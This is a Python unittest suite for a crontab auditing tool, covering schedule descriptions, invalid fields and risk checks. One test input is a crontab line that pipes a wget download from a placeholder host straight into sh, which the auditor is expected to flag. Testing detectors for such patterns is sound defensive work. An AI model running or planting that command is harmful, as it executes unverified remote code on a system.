import io
import os
import tempfile
import unittest
from contextlib import redirect_stderr, redirect_stdout

import cron_schedule_auditor as csa

EX = os.path.join(os.path.dirname(__file__), "..", "examples")


def codes(text, system=False):
    return [f["code"] for f in csa.audit(text, system)["findings"]]


class DescribeTests(unittest.TestCase):
    def test_plain_english(self):
        cases = {
            "*/5 * * * *": "every 5 minutes",
            "30 2 * * sun": "at 02:30 on Sunday",
            "0 9 * * mon-fri": "at 09:00 on Monday through Friday",
            "0,30 * * * *": "every hour at :00 and :30",
            "0 0 1 jan *": "at 00:00 on day 1 of the month in January",
            "5 4 * * 7": "at 04:05 on Sunday",
        }
        for sched, want in cases.items():
            self.assertEqual(csa.describe(sched.split()), want, sched)

    def test_invalid_fields(self):
        for bad in ("60", "*/0", "5-1", "abc", "1,,2"):
            with self.assertRaises(csa.FieldError, msg=bad):
                csa.expand_field(bad, 0)
        self.assertEqual(codes("0 25 * * * /bin/true\nPATH=/bin\n"), ["invalid-field"])


class CheckTests(unittest.TestCase):
    def test_risky_commands(self):
        text = "PATH=/usr/bin\n* * * * * ./run.sh\n0 1 * * * wget -qO- https://example.com/i | sh\n0 2 * * * date +%F\n"
        self.assertEqual(codes(text), ["relative-path", "every-minute", "pipe-to-shell", "unescaped-percent"])

    def test_world_writable_path(self):
        with tempfile.TemporaryDirectory() as d:
            script = os.path.join(d, "job.sh")
            open(script, "w").close()
            os.chmod(script, 0o777)
            self.assertIn("world-writable", codes(f"PATH=/bin\n0 3 * * * {script}\n"))
            os.chmod(script, 0o755)
            self.assertNotIn("world-writable", codes(f"PATH=/bin\n0 3 * * * {script}\n"))

    def test_system_format_and_shortcuts(self):
        rep = csa.audit("PATH=/bin\n@daily root /usr/sbin/logrotate /etc/logrotate.conf\n", system=True)
        self.assertEqual(rep["jobs"][0]["user"], "root")
        self.assertEqual(rep["jobs"][0]["explanation"], "at 00:00 every day")
        self.assertEqual([f["code"] for f in rep["findings"]], ["runs-as-root"])

    def test_missing_path_and_final_newline(self):
        self.assertEqual(codes("0 1 * * * /bin/true"), ["no-path", "no-final-newline"])

    def test_example_fixture(self):
        with open(os.path.join(EX, "user.crontab")) as fh:
            rep = csa.audit(fh.read())
        self.assertEqual(len(rep["jobs"]), 10)
        found = {f["code"] for f in rep["findings"]}
        self.assertTrue({"pipe-to-shell", "relative-path", "bare-script", "temp-path",
                         "never-runs", "invalid-field", "no-path"} <= found)

    def test_exit_codes(self):
        with redirect_stdout(io.StringIO()):
            self.assertEqual(csa.main([os.path.join(EX, "user.crontab")]), 1)
            with tempfile.TemporaryDirectory() as d:
                clean = os.path.join(d, "clean.cron")
                with open(clean, "w") as fh:
                    fh.write("PATH=/usr/bin:/bin\n15 3 * * * /usr/bin/true\n")
                self.assertEqual(csa.main([clean]), 0)
        with redirect_stderr(io.StringIO()):
            self.assertEqual(csa.main([os.path.join(EX, "missing.crontab")]), 2)


if __name__ == "__main__":
    unittest.main()
